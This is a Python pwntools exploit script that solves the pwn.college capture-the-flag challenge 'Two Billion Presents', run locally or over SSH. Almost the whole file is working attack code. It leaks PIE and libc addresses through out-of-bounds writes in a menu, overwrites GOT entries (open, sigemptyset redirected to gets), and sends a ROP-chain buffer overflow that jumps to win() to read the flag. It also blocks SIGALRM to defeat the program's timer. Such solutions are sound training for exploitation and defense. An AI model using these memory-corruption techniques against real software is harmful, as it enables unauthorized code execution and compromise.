#!/usr/bin/env python3
"""Exploit Two Billion Presents locally or over the challenge SSH session."""

import os
from pathlib import Path
import re
import shlex
import signal
import sys

from pwn import args, context, ELF, p64, process, u64

ROOT = Path(__file__).resolve().parent
ARTIFACTS = ROOT / "artifacts"
LOCAL_BINARY = ARTIFACTS / "deliver-local"

LOAD_SLEIGH = 0x12C0
MAIN = 0x1390
WIN = 0x1220
SCANF_PLT = 0x10F0
RET = 0x101A
POP_RDI_RBP = 0x1626
POP_RSI_R15_RBP = 0x1624
FEED_PRINTF_TAIL = 0x1308
ROUTE_CALLS = 0x14F9
UNWIND_TO_MENU = 0x1016
PRINTF_GOT = 0x4020
DELIVERED = 0x40B0
FORMAT_LX = 0x228E
TARGET = 0x77359400

context.log_level = "error"
LIBC_DATABASE = ELF("/lib64/libc.so.6" if args.LOCAL else ROOT / "libc.so.6")
PRINTF_LIBC = LIBC_DATABASE.symbols["printf"]
GETS_LIBC = LIBC_DATABASE.symbols["gets"]
OPEN_LIBC = LIBC_DATABASE.symbols["open"]
context.timeout = 5
MASK_AND_EXEC = (
    "import os,signal;"
    "signal.pthread_sigmask(signal.SIG_BLOCK,{signal.SIGALRM});"
    "os.execv('/challenge/deliver',['/challenge/deliver'])"
)


def block_alarm():
    import ctypes
    ctypes.CDLL(None).prctl(36, 1, 0, 0, 0)
    signal.pthread_sigmask(signal.SIG_BLOCK, {signal.SIGALRM})


def start():
    if args.LOCAL:
        ARTIFACTS.mkdir(exist_ok=True)
        binary = bytearray((ROOT / "deliver").read_bytes())
        assert binary[0x2043:0x2049] == b"/flag\0"
        binary[0x2043:0x2049] = b"flag\0\0"
        LOCAL_BINARY.write_bytes(binary)
        LOCAL_BINARY.chmod(0o755)
        (ARTIFACTS / "flag").write_text("pwn.college{LOCAL_ROP_TEST_SUCCESS}\n")
        return process([str(LOCAL_BINARY)], cwd=ARTIFACTS, preexec_fn=block_alarm)
    command = f"python3 -c {shlex.quote(MASK_AND_EXEC)}"
    return process(["ssh", "-T", "-o", "BatchMode=yes", "hacker@dojo.pwn.college", command])


def exploit(io):
    def plan(stop, value):
        io.sendlineafter(b"> ", b"5")
        io.sendlineafter(b"Stop number: ", str(stop).encode())
        io.sendlineafter(b"Elf address: ", hex(value).encode())

    io.sendlineafter(b"> ", b"5")
    io.recvuntil(b"Elves on duty:\n")
    load = int(re.search(rb"0x[0-9a-f]+", io.recvline()).group(), 16)
    pie = load - LOAD_SLEIGH
    assert pie & 0xFFF == 0
    io.sendlineafter(b"Stop number: ", b"0")
    io.sendlineafter(b"Elf address: ", hex(load).encode())

    plan(1, pie + UNWIND_TO_MENU)
    plan(-10, pie + ROUTE_CALLS)
    plan(0, pie + FEED_PRINTF_TAIL)
    plan(-5, pie + 0x2043)
    known = io.recvuntil(b" munches a carrot.\n", drop=True)
    assert known in (b"flag", b"/flag")
    plan(-5, pie + PRINTF_GOT)
    raw = io.recvuntil(b" munches a carrot.\n", drop=True)
    printf = u64(raw[:8].ljust(8, b"\0"))
    libc = printf - PRINTF_LIBC
    assert libc & 0xFFF == 0

    plan(0, pie + LOAD_SLEIGH)
    plan(-10, pie + RET)
    plan(-5, libc + OPEN_LIBC)  # restore open@GOT for win()
    plan(-8, libc + GETS_LIBC)  # sigemptyset@GOT = gets
    plan(0, pie + MAIN)

    chain = [
        pie + POP_RDI_RBP,
        pie + FORMAT_LX,
        0,
        pie + POP_RSI_R15_RBP,
        pie + DELIVERED,
        0,
        0,
        pie + SCANF_PLT,
        pie + RET,
        pie + WIN,
    ]
    payload = b"A" * 0xC0 + b"".join(p64(value) for value in chain)
    assert b"\n" not in payload
    io.sendlineafter(b"> ", b"6" + payload + b"\n")
    io.sendlineafter(b"> ", b"5")
    io.sendlineafter(b"Stop number: ", b"4")
    io.sendlineafter(b"Naughty!\n", hex(TARGET).encode())
    return io.recvuntil(b"}", timeout=10)


if __name__ == "__main__":
    tube = start()
    try:
        output = exploit(tube)
        sys.stdout.buffer.write(output)
    finally:
        tube.close()
